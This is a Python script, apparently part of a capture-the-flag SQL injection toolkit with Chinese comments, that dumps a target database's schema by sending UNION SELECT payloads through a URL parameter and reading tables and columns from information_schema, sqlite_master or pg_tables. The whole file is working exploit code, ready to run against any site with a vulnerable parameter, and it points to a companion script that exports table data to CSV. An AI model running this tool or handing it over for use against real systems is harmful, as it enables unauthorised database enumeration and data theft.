#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
库结构导出 —— 先知道有哪些表、每张表有什么字段
------------------------------------------------------------------
拿到注入点后，第一件事不是"取 flag"，而是"看清这库长什么样"。
有结构就知道该去哪找：flag 通常在 secrets / users / config 这类表里。
MySQL 走 information_schema，SQLite 走 sqlite_master，两个都试。
"""
import argparse, urllib.parse

QTABLES = [
    "(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())",
    "(SELECT group_concat(name) FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%')",
    "(SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public')",
]
QCOLS = [
    "(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='{t}')",
    "(SELECT group_concat(name) FROM pragma_table_info('{t}'))",
    "(SELECT group_concat(sql) FROM sqlite_master WHERE type='table' AND name='{t}')",
]

def build(url, key, orig, payload, comment, quote, empty_left=False):
    return build_inject_url(url, key, orig, payload, comment, quote, empty_left=empty_left)

def wraps(expr):
    return [("concat", "concat(0x7e,(%s),0x7e)" % expr),
            ("pipe", "('~'||(%s)||'~')" % expr)]

def pick(text):
    if not text:
        return None
    i = text.find("~")
    j = text.find("~", i + 1)
    return text[i + 1:j] if i >= 0 and j > i else None

def main():
    ap = argparse.ArgumentParser(
        description="库结构导出：列出所有表、每张表的字段，自动适配 MySQL 与 SQLite。",
        epilog="例：python 07_dump/schema_dump.py --url \"http://lab/vuln/get?id=1\" --param id --cols 3 --quote \"\"")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个")
    ap.add_argument("--cols", type=int, default=3, help="页面列数，默认 3")
    ap.add_argument("--pos", type=int, default=1, help="回显列序号，默认第 1 列")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符")
    ap.add_argument("--base", help="参数原始值")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    hd = parse_cli_headers(a.header, a.cookie)

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")

    def fetch(expr):
        for empty_left in (True, False):
            for _, w in wraps(expr):
                cols = ["NULL"] * a.cols
                cols[a.pos - 1] = w
                r = http(build(a.url, key, orig, " UNION SELECT " + ",".join(cols),
                               a.comment, a.quote, empty_left=empty_left),
                         headers=hd, timeout=a.timeout, retries=1)
                if r.status == 0 or r.status >= 500 or is_db_error(r.text):
                    continue
                v = pick(r.text or "")
                if v is not None:
                    return v
        return None

    info("目标 %s" % a.url)
    tnames = None
    for q in QTABLES:
        tnames = fetch(q)
        if tnames:
            break
    if not tnames:
        die("表名取不到。检查 --cols / --pos 是否是回显列，或换 04_bool 的引擎来盲取")

    tables = [t for t in tnames.split(",") if t and not t.startswith("sqlite_")]
    ok("发现 %d 张表：%s" % (len(tables), ", ".join(tables)))

    schema = {}
    for t in tables:
        cols = None
        for q in QCOLS:
            cols = fetch(q.format(t=t))
            if cols:
                break
        if cols and "CREATE TABLE" in cols.upper():
            # SQLite 的 sqlite_master.sql 给的是整句 DDL，要按顶层逗号拆、跳过表级约束
            schema[t] = sqlite_ddl_columns(cols)
        else:
            schema[t] = [c for c in (cols or "").split(",") if c]
        state = "OK" if schema[t] else "取不到"
        print("  %-24s %-4s %s" % (t, state, ", ".join(schema[t])[:100]))

    if a.json:
        json_out({"url": a.url, "tables": {k: v for k, v in schema.items()}})
        return
    print()
    if schema:
        ok("结构已导出。下一步：07_dump/data_export.py --table <表名> 把数据拉成 CSV")

if __name__ == "__main__":
    main()
